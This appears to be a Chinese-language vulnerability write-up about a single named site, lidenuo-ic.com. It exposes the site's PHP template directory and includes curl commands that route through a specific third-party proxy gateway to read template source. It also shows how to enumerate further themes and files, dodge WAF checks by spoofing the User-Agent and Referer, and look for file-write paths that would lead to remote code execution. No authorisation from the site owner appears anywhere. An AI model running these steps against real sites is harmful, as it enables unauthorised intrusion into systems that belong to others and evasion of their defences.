# Apache 直出 /template/ 模板目录：未授权读取模板源码 + `<?php echo $html; ?>` 执行外壳

## 结论

站点的模板目录 `/template/` 没有被 web 服务器规则保护，Apache 把它当普通静态目录直出：

1. `/template/index.html` 返回 **22 字节**，正文就是一行 PHP：

```
<?php echo $html; ?>
```

这个文件是站点入口 `index.php` 里 `include` 的模板外壳（变量 `$html` 即渲染结果）。
它能被匿名下载本身只是信息泄露，但**它同时证明了模板文件在渲染时被当作 PHP 执行** ——
一旦存在写模板的原语（上传 / 后台模板编辑 / 数据库落盘后再烘焙），就是直通 PHP 执行。

2. `/template/default/index.html` 返回 **4565 字节**完整模板源码（未解析）：

```
HTTP/1.1 200 OK
Content-Length: 4565
Etag: "11d5-65e8de1d18e5e-gzip"
Last-Modified: Sat, 24 Oct 2026 03:42:12 GMT

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" ...>
... {loop row='5' type='show_links_pic'} ...
... {include file="head.html"} ...
... {$web_themepath} ...
... {date('Y-m-d H:i')} ...
```

泄露内容：模板根路径、主题名、模板引擎语法族（`{loop}` / `{include file=}` / `{$var}` /
`{date(...)}` 会被求值）、变量名与 include 结构。

3. 同目录 `head.html`、`footer.html`、`list.html`、`show.html` 同样 200 可直读。

4. 阴性对照：不存在文件返回 Apache 404 / 260B 基线，排除软 404。

## 复现

### 0) 前置与出口

- 零凭据：不需要账号 / Cookie / Token。
- 可达性是个真问题：直连源站 IP 的 80/443 均超时。本例可用的是一条境内 HTTP 网关代理
  `183.240.64.46:9090`，**且 URL 的 host 必须保持 `lidenuo-ic.com`**（网关按 URI host 路由，
  换成 IP 或加 `--resolve` 会打到别的站点，造出假结果）。
- 本机若同时挂企业代理 / fake-ip，务必只走一条出口，不要 `--noproxy` 与 `-x` 混用。

### 1) 一击判定：读模板外壳（22B 即可定性）

```bash
curl -s -x http://183.240.64.46:9090 -D - \
  "http://lidenuo-ic.com/template/index.html"
```

```
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 22

<?php echo $html; ?>
```

### 2) 取完整模板源码

```bash
curl -s -x http://183.240.64.46:9090 -D - \
  "http://lidenuo-ic.com/template/default/index.html" | head -60
```

期望：200、约 4.5KB，正文含 `{loop row='5' type='show_links_pic'}`、
`{include file="head.html"}`、`{$web_themepath}`、`{date('Y-m-d H:i')}`。

### 3) 同目录横向扩面

```bash
for f in index.html head.html footer.html list.html show.html; do
  printf '/template/default/%s -> ' "$f"
  curl -s -x http://183.240.64.46:9090 -o /dev/null \
       -w '%{http_code} %{size_download}\n' \
       "http://lidenuo-ic.com/template/default/$f"
done
```

再按主题名扩：`default default2 mobile pc admin home` × 上面的文件名。
命中的模板通常还带更多字段名、后台菜单名、接口路径，可直接喂给后台入口枚举。

### 4) 阴性对照（必做）

```bash
curl -s -x http://183.240.64.46:9090 -o /dev/null \
     -w '%{http_code} %{size_download}\n' \
     "http://lidenuo-ic.com/template/default/zzz.html"
# 404 260   ← Apache 默认错误页
```

若这里也回 200 且带模板内容，说明是软 404 / 全捕获路由，前面的"命中"无效。

## 判据

| 现象 | 含义 |
|---|---|
| `/template/index.html` 200，正文为 `<?php echo $html; ?>` | 模板外壳被 include 执行 → "写模板即执行"的前置成立 |
| `/template/<theme>/index.html` 200，含 `{loop}` / `{include file=}` / `{$var}` | 模板源码未授权直读，漏洞成立 |
| 200 但正文已是渲染后的 HTML | 该目录被 rewrite 到 PHP，源码不可读；改试 `.htm` / `.tpl` 或换层级 |
| 不存在文件同样 200 | 软 404 / SPA 全捕获，结论作废 |
| 上级目录 403、具体文件 200 | 典型的"只关了目录列表、没关静态文件"配置遗漏 |

## 未闭合的部分（重要，避免误报）

本轮**没有找到写模板的原语**，因此没有闭合到 RCE。
模板内容是可执行 PHP 代码（第 1 步已证明），这只说明"若可写则可执行"，不等于已经能执行。
常见可补的写点方向（均需另行验证，不要默认成立）：

- 后台上传 / 模板编辑功能（拿到会话后）
- 数据库写入后再触发模板烘焙（`{loop}` 类模板常由 CMS 从库里取数据重新生成）
- 其他任意文件写 / 备份恢复类接口

## 常见失败原因

- **全部超时**：源站只对特定地区/出口开放。先解决出口，且不要改 URL 的 host。
- **403**：WAF 或防盗链，补真实浏览器 UA、Referer，或试尾斜杠 / 大小写变体。
- **404**：主题名不是 `default`，从首页 HTML 的 CSS/JS 路径反推 `/template/<theme>/`。
- **拿到源码后误判 RCE**：源码里出现 `<?php ... ?>` 只证明语义，不证明可写。

## 参考

同类但不同技术栈的变体：`kb:thinkphp-template-dir-static-exposed-assets-template-default`
（nginx + `/assets/template/default/` + `{$_website.title??''}`，上级目录 403、具体文件 200）。
本条的区别：Apache、路径前缀是 `/template/`、语法族是 `{loop}` / `{include file=}`，
且多了"模板外壳本身是 PHP 代码、被 include 执行"这一决定性观察点。